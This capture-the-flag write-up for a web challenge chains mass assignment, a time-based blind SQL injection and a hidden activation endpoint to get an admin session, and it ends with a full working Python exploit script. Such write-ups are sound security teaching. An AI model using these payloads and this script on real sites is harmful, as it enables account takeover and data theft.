# Paper Trail

**Category:** Web · **Points:** 250 · **Author:** devjr
**Target:** `https://16.178.198.97:8446` (Vantage Markets paper-trading demo, self-signed TLS)
**Flag:** `bypass{f5b39799929fb13f268d5c13}`

## Intro

Vantage Markets is a small paper-trading site: register, log in, buy and sell. The settings page fetches `GET /api/admin/flag` and shows it only when the client sees `role === 'admin'`, but that is a frontend check. The server returns 403 forbidden to a normal user, so we need a real admin session. The hint ("a slightly different request", and the page name "Paper Trail") points at an odd endpoint, `/api/activation-probe`.

## The chain

Three bugs stack into an admin session.

### Mass assignment on register

`POST /api/register` honours a `role` field. Sending `{"role":"admin"}` creates an admin account. The catch: admin accounts come back inactive, and login returns 403 "account not active". Only the exact string "admin" is honoured; anything else is stored as "user".

### Blind SQL injection on activation-probe

On "account not active", the login JS polls `POST /api/activation-probe {username, probe}`. The `probe` field is concatenated into a query shaped like `... WHERE username = '<username>' AND (<probe>)`. It is read-only and fully blind, always returning `{"status":"ok"}`, but it is injectable with a time-based oracle:

> `probe = "1=1 AND (SELECT CASE WHEN (<cond>) THEN (SELECT SLEEP(3)) ELSE 1 END)"`

The `SLEEP` only fires if `<username>` matches a real row, so the probe's username must be an account that exists. We use the admin account we just registered.

### Hidden activation endpoint

`POST /api/activate {username, token}` flips `is_active = 1` when `token` matches the account's 32-character hex `activation_token`. We read our own token one nibble at a time through the blind injection (binary search per nibble, threaded to finish in about a minute), activate, log in as admin, and read `GET /api/admin/flag`. The flag comes from the server environment, not the database, which is why SQL read access alone is not enough; we need the admin session.

## Traps

- The admin account is inactive on creation. You cannot log in until you activate it.
- The injected `SLEEP` only runs if the probe's username is a real row, so inject against your own registered account.
- The backend restarts and re-seeds periodically, throwing intermittent 502s, so the whole chain has to finish inside one window. The script retries past 502s and extracts the token in parallel.
- The flag is in the server environment, not the `users` table, so admin SQL read access is not the goal. The admin session is.

## TL;DR

Register with `{"role":"admin"}` (mass assignment) to get an inactive admin account. The login flow exposes a blind time-based SQL injection in `/api/activation-probe`; use it to read your own 32-hex `activation_token`. Call `/api/activate` with that token, log in as the now-active admin, and read the flag from `GET /api/admin/flag`.

## Reproduce

1. Dependencies: Python 3 and curl, both standard. No third-party libraries.
2. Run `python paper_trail.py https://16.178.198.97:8446`. The token extraction takes about a minute, and the backend's periodic 502s are retried automatically.
3. The script prints each stage (register, token, activate, login, role check) and the flag on the `[6] FLAG ->` line.

## Full exploit

```python
import os, sys, subprocess, time, json
from concurrent.futures import ThreadPoolExecutor

T = sys.argv[1] if len(sys.argv) > 1 else "https://16.178.198.97:8446"
SLEEP = 3.0        # seconds the DB sleeps when a condition is TRUE
THRESH = 2.0       # response time above which we read TRUE
HEX = "0123456789abcdef"

def curl(args, tries=8):
    """curl with retry past the backend's intermittent 502s. -k: self-signed TLS."""
    for _ in range(tries):
        out = subprocess.run(["curl", "-sk", "-m", "25"] + args,
                             capture_output=True, text=True).stdout
        if "502 Bad Gateway" not in out:
            return out
        time.sleep(1.0)
    return out

def post(ep, body, cookie=None):
    a = ["-X", "POST", T + ep, "-H", "Content-Type: application/json",
         "-d", body, "-w", "\n%{http_code}"]
    if cookie:
        a += ["-c", cookie, "-b", cookie]
    return curl(a)

def ask(cond, puser, tries=8):
    """Blind boolean oracle via time-based SQLi. puser must be an EXISTING user
    so the injected row-level SLEEP actually executes."""
    probe = "1=1 AND (SELECT CASE WHEN (%s) THEN (SELECT SLEEP(%s)) ELSE 1 END)" % (cond, SLEEP)
    body = json.dumps({"username": puser, "probe": probe})
    for _ in range(tries):
        r = subprocess.run(["curl", "-sk", "-m", "25", "-o", os.devnull,
                            "-w", "%{http_code} %{time_total}",
                            "-X", "POST", T + "/api/activation-probe",
                            "-H", "Content-Type: application/json", "-d", body],
                           capture_output=True, text=True).stdout
        try:
            code, t = r.split(); t = float(t)
        except ValueError:
            time.sleep(1); continue
        if code != "502":
            return t > THRESH
        time.sleep(1)
    return False

def register_admin(u):
    for _ in range(12):
        r = post("/api/register", json.dumps(
            {"username": u, "email": u + "@t.com", "password": "p", "role": "admin"}))
        if "registered" in r or "exists" in r:
            return True
        time.sleep(1.5)
    return False

def getchar(u, i):
    """Recover hex nibble i (1-based) of u's activation_token via binary search."""
    e = "(SELECT activation_token FROM users WHERE username='%s' LIMIT 1)" % u
    lo, hi = 0, 16
    while hi - lo > 1:
        mid = (lo + hi) // 2
        if ask("BINARY SUBSTRING(%s,%d,1) >= BINARY '%s'" % (e, i, HEX[mid]), u):
            lo = mid
        else:
            hi = mid
    return i, HEX[lo]

def extract_token(u, workers=8):
    res = {}
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for i, c in ex.map(lambda i: getchar(u, i), range(1, 33)):
            res[i] = c
    return "".join(res[i] for i in range(1, 33))

def main():
    u = "pt" + str(int(time.time()))[-6:]
    print("[*] target   :", T)
    print("[*] username :", u)
    print("[1] register admin (mass assignment role=admin) ->", register_admin(u))
    t0 = time.time()
    tok = extract_token(u)
    print("[2] activation_token via blind SQLi -> %s  (%.0fs)" % (tok, time.time() - t0))
    ok = ask("BINARY (SELECT activation_token FROM users WHERE username='%s' LIMIT 1)"
             "=BINARY '%s'" % (u, tok), u)
    print("    verified against DB:", ok)
    print("[3] activate ->", post("/api/activate",
          json.dumps({"username": u, "token": tok})).replace("\n", " | "))
    print("[4] login    ->", post("/api/login",
          json.dumps({"username": u, "password": "p"}), cookie="s.txt").replace("\n", " | "))
    print("[5] /api/me  ->", curl(["-b", "s.txt", T + "/api/me",
          "-w", "\n%{http_code}"]).replace("\n", " | "))
    flag = curl(["-b", "s.txt", T + "/api/admin/flag", "-w", "\n%{http_code}"])
    print("[6] FLAG     ->", flag.replace("\n", " | "))

if __name__ == "__main__":
    main()
```
